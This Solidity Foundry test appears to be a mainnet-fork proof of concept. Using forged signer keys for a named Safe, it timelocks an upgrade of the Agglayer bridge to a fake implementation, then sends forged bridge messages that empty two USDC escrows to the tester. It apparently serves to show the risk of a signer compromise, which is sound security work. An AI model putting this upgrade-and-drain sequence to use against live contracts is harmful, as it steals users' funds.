// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// Five forged keys of Safe 0x242dae44 replace the Agglayer bridge's code after three days. Two USDC escrows that trust the bridge's messages then pay out too. Mainnet fork, block 26,740,000.
import "./Rollups.t.sol";
interface Vm2 { function warp(uint256) external; }
contract Agg is Rollups {
    function esc(address br, address e, uint32 net) internal { uint256 b0 = b(USDC, e); uint256 m0 = b(USDC, ME); address z = ga(e, "zkMinterBurner()"); vm.prank(ME); (bool ok, bytes memory r) = br.call(abi.encodeCall(Fake.go, (address(0), e, abi.encodeWithSignature("onMessageReceived(address,uint32,bytes)", z, net, abi.encode(ME, b0))))); said("USDC escrow", ok && b(USDC, e) == 0, USDC, e, b0, m0, r); }
    function test_agg() public {
        address s = 0x242daE44F5d8fb54B198D03a94dA45B5a4413e21; address lock = 0xEf1462451C30Ea7aD8555386226059Fe837CA4EF; address pa = 0x0F99738B2Fc14D77308337f3e2596b63aE7BCC4A; address br = 0x2a3DD3EB832aF982ec71669E178424b10Dca2EDe; bytes memory up = abi.encodeCall(PA.upgrade, (br, address(new Fake())));
        order(s, lock, abi.encodeWithSignature("schedule(address,uint256,bytes,bytes32,bytes32,uint256)", pa, 0, up, bytes32(0), bytes32(0), 259200)); bytes memory ex = abi.encodeWithSignature("execute(address,uint256,bytes,bytes32,bytes32)", pa, 0, up, bytes32(0), bytes32(0)); require(!exec(Safe(s), lock, ex, 0), "no wait"); emit log("run at once: refused"); Vm2(address(vm)).warp(block.timestamp + 259200); require(exec(Safe(s), lock, ex, 0), "run"); emit log("run after three days: done");
        esc(br, 0xfe3240995c771f10D2583e8fa95F92ee40E15150, 3); esc(br, 0x70E70e58ed7B1Cec0D8ef7464072ED8A52d755eB, 1); }
}
